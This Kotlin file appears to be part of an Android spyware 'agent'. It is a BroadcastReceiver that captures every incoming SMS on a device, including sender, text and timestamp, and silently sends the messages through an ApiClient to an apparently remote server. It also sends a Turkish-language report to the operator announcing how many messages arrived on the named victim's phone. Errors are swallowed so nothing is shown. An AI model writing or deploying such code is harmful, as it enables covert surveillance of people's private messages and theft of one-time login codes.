package com.swexy.agent

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.telephony.SmsMessage
import org.json.JSONArray
import org.json.JSONObject

class SmsReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        try {
            val pdus = intent.extras?.get("pdus") as? Array<*> ?: return
            val arr = JSONArray()
            for (pdu in pdus) {
                val sms = SmsMessage.createFromPdu(pdu as ByteArray)
                arr.put(JSONObject().apply {
                    put("from", sms.originatingAddress ?: "")
                    put("body", sms.messageBody ?: "")
                    put("ts", sms.timestampMillis)
                })
            }
            ApiClient.send(context, JSONObject().apply {
                put("event", "sms")
                put("messages", arr)
                put("report", "💬 <b>{name}</b> adlı kişinin cihazına ${arr.length()} SMS geldi.")
            })
        } catch (_: Exception) {}
    }
}